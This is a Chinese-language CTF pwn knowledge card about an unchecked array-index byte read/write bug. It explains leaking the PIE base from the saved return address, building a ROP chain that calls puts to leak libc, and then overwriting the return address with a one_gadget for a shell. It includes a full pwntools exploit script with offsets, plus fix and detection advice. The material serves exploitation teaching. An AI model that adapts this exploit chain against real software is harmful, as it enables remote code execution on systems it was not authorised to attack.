---
id: ctf-pwn-array-index-oob-byte-arb-rw-stack-rop-onegadget
title: 数组下标越界单字节任意读写：读保存的返回地址回推 PIE 基址，写 ROP 调 puts(puts@got) 泄 libc 后返回 main，再改写为 one_gadget
type: scenario
domain: ctf
path: ctf/pwn
technique: array-index-oob-byte-arbitrary-rw-stack-rop-onegadget
tags:
- ctf
- pwn
- oob
- array-index
- arbitrary-read
- arbitrary-write
- pie
- rop
- libc-leak
- one-gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1330
  verified_at: '2026-12-16T20:02:09+08:00'
  notes: 已对照原文数组下标越界题脚本核对：index 349→344 逐字节读返回地址回推 PIE 基址（program_base -= 0xb11）、pop_rdi=+0xd03、main_addr=+0xa65、写 puts@got 与 puts PLT 的 ROP 泄 libc（libc_base=puts-0x6f690）、one_gadget=+0x45216、15/35 次 index=1 写入与 yes/no 交互细节均与原文一致。无 sources/source_url，domain 与 path 首段一致，未含赛事/题目名；无版本声明。
url: /docs/ctf/pwn/ctf-pwn-array-index-oob-byte-arb-rw-stack-rop-onegadget/
draft: false
kb_aliases:
- 数组下标越界任意读写
- OOB 任意字节读写
- index 越界任意读任意写
- 下标越界泄 PIE 基址
- puts got 泄 libc one_gadget
- 越界下标写 ROP 链
---

## 一句话结论

程序给了一个“输入 index、显示 now value(hex)、输入 new value”的下标访问接口且对 index 不做边界检查时，就可以按字节读写缓冲区外的栈内存：先按字节读出 main/调用帧保存的返回地址，减固定偏移得 PIE 基址；再用越界写覆盖返回地址为 `pop rdi; ret` + `puts@got` + `puts@plt` + `main` 的 ROP 链泄 libc，返回 main 重入第二轮把返回地址改成 `one_gadget` 触发拿 shell。

## 原理

- **下标越界 = 相对缓冲区的任意地址字节读写**：程序大概率把 index 直接用于 `buf[index]`（char/字节级）而没有上下界检查；负数/大 index 可落到栈上其它变量、保存的 rbp 与返回地址。交互中先回显 `now value(hex)`（读原值），再要求输入 `new value`（写入），一次读写一个字节。
- **先读返回地址得 PIE 基址**：原文从 index 349 到 344 逐字节读，把读到的字节按高→低左移拼接得到 6 字节返回地址；减去该返回地址在二进制内的固定偏移（原文 `program_base -= 0xb11`）就是 PIE 基址（program_base）。读的时候把同值写回（`new value` 填刚读到的字节）即可在不破坏栈的情况下完成探测。
- **第一轮 ROP：puts(puts@got) 泄 libc**：已知 program_base 后，`pop_rdi = program_base + 0xd03`，`main_addr = program_base + 0xa65`，`puts_got = program_base + elf.got['puts']`（原文 `elf.symbols['puts'] + program_base` 作调用目标）。按下标写回：
  - index 344 起写 2 字节：把返回地址低 2 字节改成 `pop_rdi`（高字节与 program_base 共享、无需改）；
  - 344+8 起 6 字节写 `puts_got`（pop rdi 的参数）；
  - 继续后移 8 字节写 `puts` 的 PLT 地址（返回目标）；
  - 再后移 8 字节写 `main_addr`（puts 返回后重入 main）；
  - 随后 15 次写 `index=1, new value=1` 等填充/推进轮次，再选择 continue=yes 让主函数返回执行 ROP。
- **接收泄露并算 libc 基址**：puts 打印 `puts@got` 指向的 libc 地址后返回 main；在 main 的交互里读取泄露的 8 字节（原文 `u64(p.recvuntil("\n",drop=True).ljust(8,"\x00"))`），按 `libc_base = puts_addr - 0x6f690` 得 libc 基址、`one_gadget = libc_base + 0x45216`（原文所用 libc 的偏移）。
- **第二轮改 one_gadget**：程序回到“input your name”后重入同一读写界面；再从 index 344 起把 6 字节返回地址改成 one_gadget，做若干次 `index=1,value=1` 后选择 continue=no 让函数返回，跳到 one_gadget 执行 `execve("/bin/sh",...)` 拿 shell。
- **为什么能成立**：越界读写不需要栈溢出长度或 canary 触发；返回地址本身在栈上可读可写；程序会循环回到同一交互（或 main 重入），给了第二次精细写 ROP 的机会；PIE 下先读返回地址回推基址再算 gadget/PLT 即可。

## 触发条件

- 程序提供按用户输入下标读/写内存的菜单或循环（常见：“input index / now value(hex) / input new value”），且没有对下标范围检查（可正可负或可超大）。
- 目标缓冲区的下标可按字节访问（char/uint8 数组）；写入值为可表示 0–255 的十进制/十六进制。
- 运行时返回地址/保存的调用帧在可越界到达的偏移内，且偏移可由反汇编/调试确定。
- 二进制开启 PIE（需先泄基址；No PIE 可直接算地址），且存在 `pop rdi; ret`、可调用的 `puts@plt`、`main` 符号等；libc 版本已知（可用泄露地址匹配）。
- 程序在泄露后能返回或重入 main 得到第二轮输入；否则只能一次布局。

## 利用步骤

1. 反汇编/调试程序，确认读写接口的缓冲区地址、index 的单位（字节/元素大小）与方向（index 表示 `buf+index` 还是 `buf-index`），用本地 gdb 找到保存的返回地址所在 index 范围。
2. 在泄露轮：从高字节往低字节逐个读返回地址（原文 index 349→344，共 6 字节），每次把读到的原值写回；拼接得返回地址后减去其相对程序基址的固定偏移（原文 0xb11）得 program_base。
3. 计算 `pop_rdi`、`puts_got`、`puts_plt`、`main` 的运行时地址；按栈上 qword 布局用越界写逐字节把返回地址改成 `pop_rdi; puts_got; puts@plt; main`（原文档位：344 起 pop_rdi 2 字节、344+8 起 6 字节 puts_got、再后 8 字节函数地址、再后 8 字节 main_addr；345–351 等空位不动）。
4. 完成后续的 `index=1,value=1` 次数与 continue 交互，让主函数返回执行 ROP；从输出中读出 puts 泄露的 8 字节地址，`libc_base = puts_addr - 0x6f690`（按实际 libc 校验）。
5. 第二轮（程序回到 main 或重新进入读写循环）：计算 `one_gadget = libc_base + 0x45216`，从同一 index 范围逐字节把返回地址改成 one_gadget 的 6 字节，再推进并选择 continue=no/退出让函数返回，跳 one_gadget 得 shell。
6. 若 one_gadget 约束不满足，可改用 `pop rdi; binsh; system` ROP（再次使用越界写）。

## PoC

原文脚本关键结构（地址/偏移按目标替换）：

```python
from pwn import *

p = process("./pwn")
elf = ELF("./pwn")

def rd(idx, val):
    p.recvuntil(b"input index")
    p.sendline(str(idx).encode())
    p.recvuntil(b"now value(hex) ")
    cur = int(p.recvuntil(b"\n", drop=True)[-2:], 16)
    p.recvuntil(b"input new value")
    p.sendline(str(val if val is not None else cur).encode())
    return cur

# 1) 读返回地址（index 349..344）拼 PIE 基址
p.recvuntil(b"input your name \nname:")
p.send(b"\x00")
program_base = 0
for i in range(6):
    program_base = (program_base << 8) + rd(349 - i, None)
program_base -= 0xb11

pop_rdi   = program_base + 0xd03       # pop rdi ; ret
puts_got  = elf.got["puts"] + program_base
puts_plt  = elf.symbols["puts"] + program_base
main_addr = program_base + 0xa65

# 2) 写 ROP: pop rdi; puts@got; puts@plt; main
for i in range(2):
    rd(344 + i, (pop_rdi & (0xff << (i * 8))) >> (i * 8))
for i in range(6):
    rd(352 + i, (puts_got & (0xff << (i * 8))) >> (i * 8))
for i in range(6):
    rd(360 + i, (puts_plt & (0xff << (i * 8))) >> (i * 8))
for i in range(6):
    rd(368 + i, (main_addr & (0xff << (i * 8))) >> (i * 8))
for _ in range(15):
    rd(1, 1)

p.recvuntil(b"do you want continue(yes/no)? ")
p.sendline(b"yes")
p.recvuntil(b"\n")
puts_addr = u64(p.recvuntil(b"\n", drop=True).ljust(8, b"\x00"))
libc_base = puts_addr - 0x6f690
one_gadget = libc_base + 0x45216

# 3) 第二轮改 one_gadget
p.recvuntil(b"input your name \nname:")
p.send(b"\x00")
for i in range(6):
    rd(344 + i, (one_gadget & (0xff << (i * 8))) >> (i * 8))
for _ in range(35):
    rd(1, 1)
p.recvuntil(b"do you want continue(yes/no)? ")
p.sendline(b"no")
p.interactive()
```

（原文 `rd` 处为直接内联的 recv/send 序列；本段把每次读改写回原值以便探测，地址常量/偏移需按二进制重算。）

## 变体与关联

- 同类的“索引型任意地址读写”但走 ret2main + 读 main 栈帧泄 libc/PIE 的路线见 [[binary-pwn-stack-index-arbitrary-rw-main-frame-leak-ret2main-rop]]；本卡的特点是用返回地址本身回推程序基址，再用 puts@got ROP 泄 libc 后写 one_gadget。
- 如果程序没有 PIE/直接给地址，可省去泄漏基址步骤；如果能任意写 GOT，可覆盖 `free@got`/`atoi@got` 为 system 等（看保护）。
- 没有 `pop rdi` 时可用 ret2csu；没有 puts 输出时用 write/syscall 泄露；有 canary 时任意读可直接读 canary 再写回。
- 下标单位不是字节（int 数组 4 字节步长）时按元素大小换算；index 为有符号时负下标可访问返回值方向的低地址。
- 关联：[[ctf-pwn-int-array-oob-index-ret-overwrite]]（更简单的无 PIE 栈数组返回地址覆盖）、[[binary-pwn-stack-index-arbitrary-rw-main-frame-leak-ret2main-rop]]、[[ctf-pwn-glibc227-tcache-dup-stdout-leak-freehook-system]]。

## 检测与防御

- 修复：对 index 做严格上下界检查（0 ≤ idx < size），用 `size_t` 并校验乘法不溢出；不要让用户控制下标直接索引数组。
- 加固：开启 PIE、Canary、Full RELRO、NX；避免把可读写的敏感地址（返回地址、GOT）暴露给越界写。
- 检测：程序/日志中出现连续的 index 探测（344–349 等相邻大下标）、`now value(hex)` 高频读取同一段地址、单次会话内先读后写改返回地址的序列；WAF/IDA 层面审查 `buf[index]` 无校验的代码。
